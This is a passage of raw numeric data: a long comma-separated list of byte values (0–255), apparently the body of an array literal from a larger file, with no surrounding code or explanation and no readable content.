  97, 48, 62, 66, 126, 102, 91, 53, 51, 120, 59, 127, 85, 207, 17, 108, 3, 45, 1, 70, 42, 90, 116, 108, 37, 19, 38, 90, 124, 1, 86, 35, 63, 
  104, 236, 0, 117, 111, 60, 9, 44, 23, 41, 123, 65, 98, 117, 7, 127, 92, 104, 117, 125, 8, 84, 60, 111, 83, 26, 85, 22, 26, 78, 19, 125, 90, 
  51, 21, 71, 108, 94, 109, 28, 81, 86, 34, 117, 69, 47, 83, 39, 4, 56, 118, 82, 174, 124, 120, 6, 74, 81, 23, 97, 8, 116, 93, 7, 85, 34, 55, 
  42, 14, 118, 120, 121, 91, 56, 68, 111, 51, 57, 125, 81, 122, 76, 8, 105, 13, 23, 73, 244, 80, 53, 69, 114, 2, 85, 123, 111, 74, 105, 6, 80, 
  114, 12, 95, 67, 56, 40, 96, 114, 80, 140, 34, 80, 3, 81, 108, 25, 70, 94, 54, 44, 77, 14, 52, 109, 61, 87, 75, 19, 77, 104, 58, 126, 78, 
  115, 72, 251, 89, 75, 2, 65, 14, 57, 108, 38, 48, 105, 28, 80, 111, 43, 77, 18, 82, 34, 24, 15, 28, 61, 76, 112, 40, 33, 78, 98, 78, 94, 112, 
  20, 37, 28, 66, 22, 41, 7, 31, 68, 14, 84, 89, 87, 59, 13, 107, 3, 27, 81, 86, 23, 104, 30, 117, 43, 58, 96, 56, 90, 66, 126, 118, 52, 70, 
  229, 85, 71, 123, 115, 71, 114, 60, 17, 64, 37, 99, 10, 90, 76, 22, 44, 87, 1, 58, 97, 51, 216, 21, 99, 79, 92, 147, 60, 19, 48, 123, 103, 
  115, 124, 15, 101, 51, 74, 43, 122, 85, 62, 88, 34, 86, 107, 55, 3, 79, 116, 108, 109, 116, 35, 34, 97, 75, 87, 115, 3, 112, 120, 14, 60, 16, 
  53, 103, 26, 24, 112, 66, 76, 94, 25, 16, 108, 4, 13, 92, 112, 120, 96, 114, 7, 62, 38, 125, 26, 60, 36, 79, 110, 73, 64, 74, 120, 16, 53, 9, 
  91, 84, 83, 118, 66, 34, 81, 22, 8, 67, 98, 70, 25, 107, 3, 117, 43, 121, 118, 92, 33, 95, 61, 59, 51, 110, 72, 93, 52, 63, 27, 76, 113, 108, 
  137, 33, 97, 15, 74, 93, 54, 94, 29, 37, 121, 70, 3, 87, 122, 124, 78, 49, 118, 98, 106, 19, 109, 6, 99, 62, 42, 21, 96, 46, 114, 56, 85, 66, 
  96, 93, 93, 51, 98, 64, 72, 79, 123, 29, 90, 77, 57, 119, 26, 27, 112, 60, 7, 52, 87, 95, 15, 46, 34, 47, 39, 208, 112, 80, 123, 5, 122, 111, 
  6, 17, 81, 59, 126, 49, 46, 53, 84, 125, 120, 37, 76, 81, 30, 117, 42, 33, 35, 102, 33, 108, 17, 0, 25, 107, 5, 125, 4, 117, 0, 57, 39, 56, 
  69, 85, 90, 106, 43, 67, 4, 42, 115, 59, 30, 106, 119, 91, 73, 51, 26, 79, 124, 97, 56, 61, 45, 2, 107, 124, 63, 98, 35, 249, 67, 123, 10, 
  75, 49, 38, 90, 31, 118, 123, 85, 24, 34, 121, 98, 103, 110, 28, 3, 38, 68, 107, 56, 73, 77, 85, 100, 41, 44, 9, 71, 112, 51, 124, 0, 68, 69, 
  58, 4, 77, 80, 51, 120, 173, 127, 71, 23, 115, 91, 91, 31, 59, 101, 5, 116, 124, 62, 104, 97, 24, 79, 20, 17, 9, 98, 84, 113, 8, 48, 75, 32, 
  3, 62, 28, 36, 121, 11, 89, 73, 108, 62, 114, 89, 75, 52, 82, 84, 84, 113, 10, 100, 127, 57, 28, 129, 74, 46, 9, 39, 61, 23, 53, 117, 7, 18, 
  89, 42, 115, 112, 8, 55, 116, 97, 54, 7, 123, 21, 37, 18, 52, 6, 38, 24, 75, 9, 99, 55, 22, 115, 246, 16, 99, 54, 0, 16, 102, 7, 28, 7, 3, 
  108, 97, 79, 108, 30, 119, 56, 105, 14, 18, 70, 212, 27, 100, 100, 37, 213, 4, 40, 120, 97, 72, 82, 64, 29, 87, 58, 97, 63, 50, 6, 65, 75, 
  37, 104, 36, 60, 161, 39, 34, 36, 122, 46, 76, 30, 7, 111, 43, 24, 41, 114, 24, 7, 243, 36, 96, 108, 53, 97, 115, 113, 67, 48, 39, 54, 31, 
  24, 10, 47, 105, 126, 1, 15, 116, 38, 72, 89, 15, 26, 17, 6, 69, 0, 53, 91, 113, 84, 15, 61, 53, 99, 106, 80, 116, 71, 31, 25, 76, 66, 36, 
  14, 84, 105, 24, 70, 3, 66, 78, 62, 46, 2, 33, 87, 80, 56, 30, 30, 56, 97, 114, 47, 52, 123, 81, 37, 55, 113, 55, 87, 126, 66, 53, 9, 77, 
  100, 25, 15, 45, 45, 3, 40, 68, 98, 0, 120, 38, 47, 40, 6, 57, 111, 73, 83, 0, 5, 48, 95, 81, 59, 61, 70, 44, 116, 45, 121, 76, 118, 26, 91, 
  90, 1, 41, 72, 80, 102, 92, 77, 49, 70, 59, 143, 125, 126, 42, 29, 107, 108, 59, 61, 21, 9, 127, 104, 66, 63, 16, 112, 74, 72, 68, 5, 64, 43, 
  58, 115, 112, 13, 98, 121, 77, 119, 108, 50, 87, 109, 111, 115, 12, 116, 85, 1, 68, 104, 88, 44, 59, 69, 47, 166, 88, 83, 91, 28, 8, 102, 
  122, 37, 72, 85, 10, 127, 7, 48, 32, 104, 61, 35, 19, 39, 51, 92, 38, 35, 70, 122, 113, 47, 103, 5, 159, 125, 104, 111, 86, 25, 107, 99, 3, 
  123, 40, 88, 47, 75, 14, 6, 83, 30, 19, 105, 98, 8, 102, 53, 96, 74, 57, 67, 54, 92, 57, 101, 21, 54, 65, 52, 31, 69, 124, 102, 19, 79, 79, 
  116, 35, 2, 84, 8, 97, 124, 36, 2, 70, 0, 27, 18, 52, 59, 124, 113, 1, 79, 104, 117, 7, 10, 50, 83, 61, 23, 102, 30, 120, 78, 20, 13, 30, 40, 
  122, 86, 60, 71, 5, 116, 7, 96, 97, 21, 1, 72, 94, 36, 16, 85, 53, 121, 27, 40, 9, 50, 34, 48, 116, 75, 95, 97, 119, 36, 21, 55, 56, 76, 62, 
  100, 48, 3, 9, 1, 23, 119, 33, 110, 56, 47, 43, 113, 82, 45, 60, 109, 71, 123, 26, 41, 79, 123, 24, 69, 20, 86, 98, 124, 14, 35, 18, 11, 87, 
  91, 54, 59, 22, 79, 13, 24, 61, 93, 16, 6, 89, 99, 105, 37, 51, 126, 50, 87, 92, 2, 7, 104, 57, 53, 57, 9, 43, 127, 111, 123, 55, 20, 1, 116, 
  110, 79, 124, 93, 107, 77, 12, 125, 80, 97, 126, 6, 119, 102, 54, 0, 98, 112, 21, 33, 5, 115, 55, 6, 78, 85, 69, 74, 106, 38, 124, 13, 21, 9, 
  44, 115, 84, 76, 233, 57, 119, 50, 5, 127, 229, 6, 95, 118, 93, 97, 25, 123, 4, 35, 54, 108, 122, 68, 60, 21, 4, 28, 36, 58, 8, 20, 57, 48, 
  22, 44, 87, 43, 77, 80, 103, 99, 156, 254, 123, 125, 94, 17, 20, 90, 5, 93, 9, 112, 44, 94, 52, 34, 4, 119, 107, 44, 126, 89, 99, 37, 178, 
  60, 68, 66, 43, 117, 53, 9, 32, 81, 94, 15, 39, 24, 58, 5, 18, 23, 225, 31, 3, 93, 17, 44, 144, 37, 56, 124, 56, 126, 114, 48, 13, 64, 81, 
  45, 72, 58, 80, 83, 88, 122, 82, 67, 62, 42, 100, 7, 90, 8, 98, 99, 33, 71, 110, 76, 130, 179, 118, 46, 28, 94, 119, 114, 43, 97, 17, 96, 15, 
  72, 73, 10, 61, 26, 99, 99, 76, 3, 1, 49, 173, 91, 34, 92, 91, 110, 117, 22, 67, 100, 15, 62, 53, 12, 104, 7, 8, 96, 252, 4, 58, 22, 70, 27, 
  148, 111, 78, 45, 0, 105, 27, 17, 62, 123, 21, 44, 23, 6, 111, 54, 63, 64, 9, 47, 104, 112, 9, 126, 97, 125, 65, 80, 115, 113, 64, 23, 238, 
  141, 57, 108, 24, 105, 101, 75, 9, 80, 61, 56, 30, 0, 10, 115, 13, 125, 73, 64, 64, 49, 48, 90, 141, 104, 37, 122, 90, 41, 81, 11, 93, 75, 
  78, 62, 86, 25, 32, 91, 92, 74, 162, 102, 16, 114, 59, 62, 81, 137, 115, 75, 107, 30, 59, 6, 100, 37, 114, 31, 20, 20, 116, 72, 98, 45, 84, 
  5, 42, 78, 56, 124, 25, 63, 23, 118, 4, 78, 106, 122, 37, 55, 39, 59, 39, 9, 239, 202, 60, 39, 106, 18, 115, 54, 62, 64, 60, 70, 61, 93, 6, 
  22, 90, 51, 6, 95, 105, 16, 116, 113, 254, 22, 109, 5, 20, 17, 125, 222, 3, 0, 46, 7, 18, 90, 75, 115, 144, 68, 68, 1, 86, 8, 84, 126, 209, 
  1, 124, 121, 127, 83, 76, 19, 35, 54, 8, 49, 53, 51, 11, 80, 25, 63, 116, 113, 25, 28, 22, 49, 79, 61, 110, 121, 59, 88, 75, 95, 121, 55, 32, 
  99, 52, 84, 24, 122, 71, 71, 99, 101, 6, 46, 93, 73, 25, 64, 22, 86, 94, 9, 41, 17, 36, 65, 123, 14, 100, 44, 22, 2, 47, 11, 54, 27, 56, 125, 
  104, 6, 74, 124, 211, 70, 98, 101, 111, 77, 95, 69, 107, 118, 51, 120, 18, 70, 78, 97, 42, 24, 37, 65, 58, 63, 77, 118, 54, 48, 121, 40, 9, 
  134, 116, 41, 12, 92, 3, 127, 51, 111, 119, 126, 81, 189, 24, 86, 7, 52, 111, 129, 27, 114, 44, 49, 94, 15, 37, 16, 174, 77, 105, 121, 91, 
  111, 118, 44, 51, 200, 30, 45, 19, 115, 117, 35, 4, 75, 218, 100, 124, 122, 105, 97, 122, 34, 46, 60, 71, 43, 45, 109, 67, 57, 35, 123, 58, 
  106, 21, 57, 54, 103, 49, 184, 53, 60, 72, 67, 179, 65, 93, 10, 53, 31, 94, 79, 13, 13, 85, 73, 78, 41, 119, 100, 48, 80, 120, 120, 46, 80, 
  114, 104, 114, 209, 37, 20, 114, 109, 119, 5, 100, 53, 93, 83, 35, 123, 48, 19, 93, 74, 69, 31, 107, 104, 59, 100, 53, 99, 112, 165, 125, 90, 
  171, 22, 133, 33, 103, 33, 42, 14, 94, 18, 93, 37, 81, 82, 100, 100, 25, 70, 98, 77, 120, 5, 97, 62, 12, 51, 78, 68, 101, 108, 21, 25, 36, 
  103, 24, 138, 14, 78, 87, 54, 119, 72, 48, 79, 20, 17, 120, 54, 75, 126, 72, 23, 125, 105, 119, 97, 75, 45, 49, 17, 7, 46, 66, 94, 49, 18, 
  17, 124, 216, 75, 10, 160, 85, 27, 4, 186, 15, 26, 54, 83, 69, 4, 64, 27, 67, 7, 202, 88, 68, 1, 55, 5, 88, 100, 99, 118, 23, 98, 108, 12, 
  66, 42, 118, 17, 80, 36, 110, 61, 65, 4, 94, 3, 239, 40, 124, 106, 14, 32, 51, 68, 56, 19, 27, 13, 44, 97, 115, 15, 84, 19, 82, 73, 56, 114, 
  67, 20, 68, 86, 94, 105, 80, 82, 126, 95, 20, 62, 99, 60, 25, 98, 7, 60, 64, 86, 34, 61, 63, 110, 27, 19, 88, 47, 87, 69, 21, 125, 24, 61, 
  92, 93, 12, 6, 66, 120, 80, 126, 30, 70, 62, 5, 68, 70, 69, 10, 40, 36, 62, 73, 118, 98, 64, 7, 97, 111, 51, 122, 122, 103, 28, 86, 69, 73, 
  104, 40, 43, 103, 56, 185, 121, 95, 59, 58, 113, 87, 37, 86, 29, 45, 119, 41, 26, 56, 52, 15, 125, 9, 68, 43, 39, 84, 35, 86, 131, 25, 69, 
  57, 3, 4, 6, 99, 12, 93, 122, 125, 13, 33, 65, 38, 40, 1, 48, 58, 120, 8, 92, 132, 96, 52, 116, 14, 64, 63, 13, 124, 19, 47, 2, 30, 35, 39, 
  52, 116, 22, 65, 89, 9, 24, 50, 24, 100, 94, 16, 104, 86, 60, 19, 4, 19, 18, 115, 47, 61, 6, 72, 53, 53, 71, 93, 125, 27, 89, 91, 14, 105, 
  84, 7, 155, 28, 88, 186, 56, 127, 67, 4, 25, 96, 81, 4, 104, 0, 80, 8, 113, 116, 36, 95, 112, 137, 84, 71, 16, 87, 77, 33, 107, 78, 71, 40, 
  115, 96, 29, 125, 123, 103, 65, 47, 53, 92, 166, 53, 31, 217, 206, 9, 86, 72, 119, 118, 70, 43, 71, 88, 18, 7, 65, 10, 146, 127, 123, 124, 
  88, 3, 127, 61, 83, 26, 51, 40, 50, 210, 214, 36, 58, 46, 96, 35, 90, 63, 3, 53, 10, 44, 7, 74, 125, 108, 102, 39, 23, 121, 43, 107, 107, 
  113, 126, 38, 54, 85, 119, 121, 23, 55, 31, 22, 17, 49, 85, 122, 105, 117, 14, 12, 114, 17, 1, 88, 76, 78, 114, 1, 37, 96, 120, 34, 107, 40, 
  123, 109, 78, 97, 32, 48, 90, 67, 106, 18, 114, 86, 63, 76, 92, 58, 63, 218, 52, 102, 110, 241, 110, 31, 102, 56, 41, 8, 120, 125, 106, 34, 
  6, 23, 112, 53, 70, 20, 126, 106, 46, 20, 28, 152, 80, 19, 24, 117, 12, 72, 10, 76, 124, 57, 72, 3, 13, 91, 35, 57, 9, 63, 73, 253, 47, 24, 
  32, 65, 73, 80, 124, 51, 59, 14, 60, 13, 29, 124, 127, 57, 18, 108, 88, 38, 0, 46, 19, 6, 120, 15, 42, 110, 204, 74, 51, 56, 17, 127, 103, 
  46, 92, 16, 9, 21, 88, 39, 112, 200, 255, 29, 16, 180, 147, 248, 236, 21, 93, 68, 77, 131, 23, 87, 4, 45, 42, 79, 114, 109, 117, 125, 115, 
  46, 126, 19, 21, 68, 55, 126, 27, 124, 107, 16, 96, 50, 60, 124, 43, 57, 86, 78, 28, 97, 126, 31, 35, 15, 65, 74, 101, 111, 127, 29, 18, 74, 
  83, 81, 43, 87, 110, 99, 28, 15, 116, 90, 112, 85, 43, 51, 98, 99, 33, 29, 49, 92, 71, 47, 11, 74, 22, 107, 74, 120, 92, 19, 65, 46, 123, 6, 
  71, 1, 105, 44, 8, 82, 39, 102, 95, 9, 46, 43, 51, 53, 102, 16, 98, 31, 88, 14, 120, 2, 89, 14, 106, 65, 78, 69, 2, 1, 94, 4, 112, 99, 114, 
  39, 49, 60, 31, 38, 55, 52, 65, 112, 48, 110, 20, 113, 43, 93, 71, 18, 0, 109, 126, 64, 70, 64, 14, 50, 45, 70, 93, 13, 87, 105, 34, 21, 32, 
  96, 22, 65, 63, 51, 9, 27, 127, 83, 43, 58, 113, 48, 85, 6, 51, 95, 73, 83, 125, 71, 34, 35, 64, 115, 79, 73, 32, 95, 37, 35, 2, 56, 34, 100, 
  1, 102, 66, 34, 99, 56, 124, 61, 73, 32, 25, 94, 85, 0, 95, 121, 21, 18, 124, 114, 74, 4, 81, 33, 69, 75, 36, 103, 22, 48, 126, 62, 61, 104, 
  32, 87, 60, 6, 9, 80, 78, 41, 125, 113, 106, 105, 90, 34, 108, 22, 2, 85, 37, 127, 89, 102, 20, 10, 10, 33, 22, 32, 34, 37, 79, 2, 99, 106, 
  53, 77, 3, 119, 19, 17, 69, 17, 74, 93, 33, 9, 108, 64, 111, 94, 120, 36, 79, 45, 42, 152, 0, 102, 25, 118, 82, 117, 102, 111, 4, 88, 114, 
  47, 54, 57, 43, 2, 5, 40, 11, 82, 43, 54, 32, 95, 14, 120, 64, 39, 117, 95, 72, 56, 36, 56, 87, 8, 79, 73, 94, 19, 103, 108, 68, 28, 107, 38, 
  114, 28, 119, 63, 74, 37, 98, 78, 70, 8, 167, 169, 199, 152, 107, 66, 125, 28, 76, 14, 89, 36, 39, 25, 61, 101, 80, 40, 15, 63, 21, 12, 122, 
  6, 28, 57, 23, 27, 4, 76, 23, 72, 55, 13, 70, 33, 96, 80, 12, 25, 73, 124, 7, 79, 110, 14, 79, 106, 76, 2, 44, 59, 29, 109, 97, 65, 5, 67, 
  33, 72, 28, 71, 79, 8, 59, 75, 81, 95, 115, 50, 113, 121, 42, 121, 30, 7, 97, 64, 62, 17, 74, 21, 121, 22, 15, 120, 93, 58, 77, 27, 54, 117, 
  5, 69, 38, 66, 95, 37, 46, 59, 38, 41, 115, 58, 80, 100, 103, 18, 74, 122, 14, 44, 73, 74, 4, 85, 46, 93, 10, 4, 96, 55, 15, 74, 25, 55, 89, 
  68, 60, 26, 49, 68, 116, 43, 39, 115, 87, 75, 105, 96, 59, 0, 64, 109, 50, 70, 112, 16, 8, 74, 20, 221, 220, 99, 116, 72, 128, 129, 229, 179, 
  68, 76, 124, 50, 84, 87, 54, 96, 102, 10, 64, 28, 15, 48, 39, 88, 226, 231, 103, 113, 126, 9, 27, 30, 65, 43, 88, 1, 15, 37, 90, 50, 25, 111, 
  44, 53, 212, 59, 39, 76, 18, 12, 86, 111, 91, 112, 86, 92, 3, 82, 92, 9, 91, 115, 187, 176, 68, 102, 38, 123, 16, 8, 123, 86, 25, 122, 108, 
  3, 25, 126, 79, 65, 73, 74, 21, 24, 95, 59, 103, 99, 250, 159, 44, 16, 81, 105, 145, 233, 12, 106, 46, 38, 85, 122, 93, 105, 60, 87, 46, 7, 
  13, 46, 86, 0, 82, 14, 79, 91, 105, 78, 28, 51, 71, 40, 26, 60, 76, 13, 30, 2, 126, 59, 81, 74, 38, 41, 97, 12, 13, 191, 95, 103, 116, 79, 
  126, 75, 31, 2, 126, 85, 91, 121, 127, 2, 34, 43, 95, 63, 125, 67, 71, 106, 103, 23, 4, 17, 59, 100, 20, 107, 39, 5, 16, 8, 108, 78, 31, 125, 
  73, 44, 57, 54, 53, 116, 139, 148, 53, 14, 13, 120, 62, 61, 163, 95, 93, 1, 8, 51, 101, 92, 84, 57, 125, 30, 35, 47, 59, 67, 69, 4, 115, 121, 
  13, 37, 76, 116, 13, 39, 105, 111, 121, 100, 53, 86, 60, 28, 14, 10, 34, 82, 53, 91, 68, 16, 4, 93, 70, 31, 82, 12, 58, 96, 65, 20, 73, 2, 
  68, 109, 55, 101, 65, 70, 120, 130, 51, 16, 53, 56, 94, 78, 63, 75, 84, 40, 26, 101, 92, 43, 101, 92, 59, 55, 116, 97, 16, 17, 95, 88, 44, 3, 
  69, 44, 78, 80, 85, 37, 91, 6, 67, 96, 85, 14, 51, 39, 112, 111, 15, 96, 27, 72, 101, 155, 27, 78, 110, 21, 34, 89, 49, 101, 70, 44, 48, 178, 
  99, 22, 41, 120, 44, 17, 113, 8, 119, 57, 90, 147, 3, 6, 10, 92, 90, 124, 90, 34, 89, 69, 17, 222, 64, 116, 69, 116, 32, 121, 84, 35, 114, 
  41, 17, 207, 57, 103, 41, 64, 124, 96, 92, 74, 109, 57, 70, 215, 26, 29, 27, 26, 42, 14, 91, 21, 92, 67, 81, 119, 117, 112, 99, 1, 75, 15, 
  53, 47, 21, 56, 90, 45, 123, 110, 67, 111, 19, 57, 55, 23, 49, 36, 107, 115, 88, 53, 9, 7, 38, 80, 80, 5, 34, 39, 0, 40, 52, 58, 30, 100, 55, 
  61, 91, 110, 51, 88, 49, 17, 73, 106, 124, 89, 7, 19, 28, 41, 26, 95, 116, 31, 27, 38, 66, 87, 121, 75, 117, 95, 113, 115, 108, 22, 58, 38, 
  104, 34, 109, 10, 2, 87, 101, 94, 18, 117, 5, 87, 34, 3, 84, 44, 125, 110, 65, 25, 32, 68, 60, 77, 21, 46, 52, 123, 92, 116, 124, 7, 109, 97, 
  34, 66, 210, 147, 46, 31, 109, 112, 14, 65, 166, 50, 25, 17, 71, 105, 119, 72, 98, 25, 94, 41, 53, 60, 115, 80, 120, 22, 58, 110, 83, 255, 
  95, 5, 117, 50, 30, 5, 88, 24, 83, 110, 121, 173, 10, 57, 126, 166, 127, 21, 44, 214, 56, 45, 0, 52, 48, 114, 17, 105, 67, 75, 4, 178, 71, 
  32, 221, 238, 9, 6, 29, 185, 88, 88, 0, 85, 89, 16, 115, 70, 82, 105, 73, 145, 87, 49, 22, 238, 5, 110, 136, 203, 73, 55, 40, 42, 18, 117, 
  124, 110, 90, 123, 66, 102, 30, 69, 74, 138, 39, 170, 8, 35, 72, 249, 38, 27, 34, 149, 102, 65, 38, 111, 121, 9, 110, 148, 81, 187, 84, 74, 
  26, 176, 11, 71, 3, 127, 67, 251, 100, 86, 97, 52, 154, 240, 238, 46, 237, 82, 192, 104, 140, 227, 222, 30, 185, 219, 245, 177, 17, 92, 54, 
  97, 11, 3, 107, 20, 64, 83, 84, 100, 22, 110, 123, 71, 86, 94, 37, 37, 68, 4, 42, 109, 109, 8, 113, 57, 114, 124, 110, 37, 56, 119, 97, 24, 
  80, 62, 81, 54, 126, 113, 17, 49, 108, 81, 53, 34, 88, 107, 56, 27, 97, 44, 14, 116, 31, 41, 109, 106, 58, 121, 98, 75, 93, 90, 98, 255, 245, 
  120, 79, 89, 57, 68, 98, 31, 28, 73, 10, 124, 30, 102, 125, 39, 115, 26, 53, 16, 87, 16, 51, 119, 121, 40, 103, 45, 109, 52, 95, 88, 3, 18, 
  80, 90, 7, 5, 16, 89, 4, 34, 111, 30, 47, 87, 86, 29, 9, 101, 55, 1, 89, 25, 106, 98, 110, 13, 3, 79, 98, 47, 20, 78, 22, 84, 77, 11, 133, 
  192, 71, 11, 9, 74, 131, 122, 142, 32, 101, 32, 34, 61, 31, 106, 39, 62, 3, 160, 187, 115, 44, 34, 79, 42, 81, 29, 109, 114, 20, 77, 58, 54, 
  8, 10, 101, 102, 72, 61, 15, 78, 31, 42, 50, 73, 64, 61, 114, 7, 51, 21, 181, 210, 88, 188, 38, 88, 85, 70, 77, 22, 4, 38, 39, 0, 76, 99, 5, 
  94, 5, 36, 83, 68, 74, 63, 93, 39, 66, 45, 75, 63, 108, 102, 99, 23, 112, 66, 36, 93, 114, 30, 61, 164, 136, 187, 110, 77, 65, 222, 183, 23, 
  97, 239, 191, 64, 15, 69, 77, 210, 61, 91, 48, 115, 59, 26, 7, 47, 123, 92, 37, 30, 80, 46, 74, 8, 29, 86, 12, 49, 36, 13, 120, 111, 42, 118, 
  82, 27, 44, 125, 11, 125, 110, 119, 33, 112, 23, 0, 14, 79, 86, 63, 93, 124, 58, 44, 57, 120, 102, 82, 99, 96, 166, 149, 201, 181, 230, 191, 
  218, 221, 255, 249, 241, 158, 164, 160, 212, 243, 156, 161, 171, 137, 208, 240, 201, 204, 195, 184, 241, 234, 151, 254, 137, 199, 167, 177, 
  140, 243, 226, 163, 179, 172, 235, 220, 218, 236, 240, 194, 217, 191, 247, 205, 176, 147, 151, 129, 187, 147, 254, 205, 213, 220, 247, 190, 
  145, 144, 200, 190, 201, 238, 142, 254, 169, 211, 141, 229, 185, 74, 114, 38, 60, 117, 5, 80, 35, 15, 3, 25, 107, 3, 1, 82, 80, 44, 86, 73, 
  21, 19, 94, 0, 97, 126, 104, 105, 96, 22, 67, 104, 250, 200, 25, 219, 31, 46, 80, 125, 101, 112, 3, 30, 97, 94, 39, 8, 76, 117, 69, 78, 43, 
  14, 71, 111, 30, 59, 34, 118, 21, 117, 18, 124, 50, 45, 44, 89, 93, 93, 52, 124, 198, 73, 9, 40, 207, 143, 162, 153, 80, 0, 104, 8, 138, 56, 
  109, 112, 173, 95, 57, 95, 61, 240, 86, 217, 40, 57, 107, 119, 114, 74, 27, 73, 75, 96, 126, 51, 36, 75, 60, 9, 54, 54, 71, 43, 50, 92, 108, 
  50, 75, 22, 98, 47, 92, 52, 54, 94, 103, 113, 14, 76, 76, 41, 126, 120, 43, 15, 2, 104, 78, 47, 102, 245, 195, 166, 179, 137, 180, 236, 139, 
  182, 205, 184, 255, 190, 217, 169, 253, 246, 205, 134, 213, 146, 250, 241, 183, 244, 165, 166, 185, 171, 176, 197, 236, 182, 242, 159, 142, 
  245, 185, 190, 244, 144, 141, 199, 187, 207, 226, 238, 165, 192, 224, 247, 247, 129, 233, 223, 150, 232, 155, 210, 135, 227, 232, 247, 221, 
  243, 253, 192, 240, 160, 240, 232, 193, 138, 245, 19, 41, 7, 84, 93, 33, 13, 112, 2, 39, 97, 108, 141, 173, 229, 219, 10, 79, 181, 184, 110, 
  70, 211, 140, 98, 49, 192, 158, 111, 74, 195, 154, 27, 54, 187, 225, 92, 0, 132, 234, 18, 90, 239, 130, 1, 84, 170, 60, 223, 251, 226, 101, 
  218, 228, 58, 5, 171, 250, 239, 215, 57, 69, 80, 152, 87, 61, 44, 23, 153, 93, 47, 235, 103, 187, 22, 5, 243, 253, 237, 144, 33, 150, 14, 
  147, 212, 238, 250, 18, 109, 71, 116, 25, 89, 248, 55, 133, 32, 30, 62, 89, 223, 244, 44, 84, 247, 24, 150, 144, 140, 17, 220, 68, 181, 28, 
  215, 162, 179, 117, 195, 74, 226, 4, 170, 68, 217, 159, 184, 90, 162, 24, 108, 151, 222, 147, 90, 179, 237, 219, 245, 46, 247, 77, 253, 183, 
  82, 104, 96, 164, 136, 94, 95, 6, 1, 210, 6, 245, 191, 36, 118, 97, 198, 10, 68, 200, 61, 240, 62, 205, 197, 88, 74, 43, 246, 11, 90, 183, 
  194, 155, 220, 84, 247, 109, 248, 193, 232, 79, 124, 172, 59, 81, 240, 227, 64, 124, 55, 143, 112, 250, 209, 155, 77, 171, 140, 202, 186, 11, 
  81, 0, 211, 10, 169, 74, 161, 177, 42, 105, 251, 252, 69, 73, 180, 178, 124, 85, 204, 179, 58, 91, 132, 252, 102, 62, 171, 187, 42, 58, 207, 
  219, 94, 53, 103, 183, 210, 61, 191, 197, 82, 177, 224, 130, 211, 40, 175, 229, 57, 121, 196, 196, 91, 201, 205, 108, 98, 214, 60, 179, 90, 
  32, 111, 111, 179, 108, 241, 238, 201, 70, 160, 85, 76, 54, 165, 63, 12, 105, 142, 53, 62, 210, 243, 181, 133, 57, 163, 49, 108, 223, 157, 
  59, 15, 108, 252, 98, 46, 244, 53, 43, 238, 134, 83, 132, 100, 234, 67, 108, 236, 60, 137, 172, 63, 34, 217, 30, 106, 37, 178, 175, 77, 102, 
  2, 242, 119, 239, 134, 20, 48, 94, 99, 73, 199, 147, 186, 223, 253, 163, 22, 228, 79, 91, 189, 141, 31, 233, 110, 94, 82, 76, 72, 31, 124, 
  101, 68, 222, 6, 149, 18, 183, 70, 123, 36, 87, 35, 236, 61, 3, 148, 135, 205, 137, 3, 205, 227, 182, 41, 122, 72, 54, 183, 186, 39, 84, 153, 
  185, 68, 239, 18, 126, 90, 121, 227, 191, 197, 181, 207, 0, 248, 203, 239, 72, 74, 220, 99, 226, 112, 161, 240, 142, 96, 92, 42, 176, 1, 253, 
  47, 142, 102, 184, 88, 138, 32, 239, 176, 207, 164, 234, 31, 129, 103, 112, 251, 116, 200, 157, 16, 218, 105, 136, 151, 158, 32, 111, 150, 
  251, 9, 114, 239, 207, 1, 12, 2, 53, 56, 231, 206, 64, 156, 151, 37, 228, 245, 215, 59, 92, 182, 203, 35, 166, 138, 205, 108, 193, 221, 86, 
  66, 235, 208, 197, 55, 234, 55, 106, 219, 45, 80, 129, 60, 21, 190, 204, 55, 220, 42, 163, 76, 196, 25, 137, 124, 251, 20, 248, 113, 129, 56, 
  241, 117, 218, 115, 204, 109, 253, 184, 174, 23, 24, 28, 18, 223, 47, 13, 88, 224, 137, 39, 113, 153, 87, 254, 96, 105, 91, 212, 5, 130, 34, 
  105, 40, 241, 246, 224, 251, 157, 68, 90, 254, 91, 210, 217, 152, 60, 56, 64, 77, 151, 144, 214, 251, 71, 19, 167, 161, 196, 195, 1, 97, 206, 
  19, 187, 101, 35, 30, 93, 253, 52, 115, 240, 126, 179, 128, 178, 5, 232, 140, 123, 131, 35, 168, 254, 55, 1, 233, 99, 26, 191, 175, 1, 199, 
  239, 31, 83, 17, 6, 149, 227, 237, 7, 62, 121, 77, 23, 107, 204, 177, 19, 203, 100, 138, 48, 187, 126, 220, 188, 237, 47, 55, 187, 237, 228, 
  40, 40, 144, 51, 138, 139, 116, 37, 152, 91, 103, 16, 202, 113, 186, 74, 33, 87, 147, 172, 136, 141, 100, 164, 219, 30, 44, 205, 224, 152, 
  167, 208, 177, 197, 140, 251, 112, 223, 76, 217, 151, 73, 151, 228, 176, 172, 221, 212, 127, 41, 100, 183, 209, 45, 208, 31, 200, 42, 70, 
  195, 202, 218, 214, 68, 191, 28, 210, 71, 116, 184, 243, 91, 18, 93, 67, 105, 183, 186, 116, 238, 66, 11, 173, 34, 24, 101, 25, 158, 164, 37, 
  214, 19, 65, 250, 155, 253, 156, 207, 17, 236, 37, 166, 176, 253, 71, 36, 252, 189, 57, 117, 132, 156, 68, 94, 197, 230, 113, 101, 135, 187, 
  112, 115, 181, 172, 59, 109, 171, 253, 21, 37, 151, 188, 79, 121, 184, 253, 20, 58, 145, 151, 20, 60, 158, 142, 100, 101, 201, 138, 4, 68, 
  229, 249, 123, 117, 242, 206, 114, 18, 225, 138, 19, 44, 151, 255, 68, 94, 209, 131, 82, 72, 179, 251, 30, 112, 142, 195, 62, 98, 158, 181, 
  20, 141, 148, 47, 245, 244, 255, 243, 22, 64, 179, 183, 108, 232, 128, 1, 21, 228, 124, 168, 19, 233, 83, 119, 244, 58, 222, 113, 104, 98, 
  50, 175, 221, 220, 215, 108, 159, 164, 83, 25, 237, 165, 34, 233, 234, 205, 113, 148, 53, 44, 196, 220, 226, 243, 181, 151, 61, 124, 252, 
  191, 97, 216, 8, 166, 47, 67, 115, 195, 54, 116, 127, 128, 39, 67, 238, 139, 136, 75, 189, 118, 227, 243, 239, 40, 142, 200, 30, 75, 216, 
  161, 104, 101, 144, 161, 92, 244, 84, 149, 50, 30, 77, 119, 119, 112, 225, 16, 9, 249, 196, 206, 168, 49, 101, 46, 168, 21, 241, 128, 1, 175, 
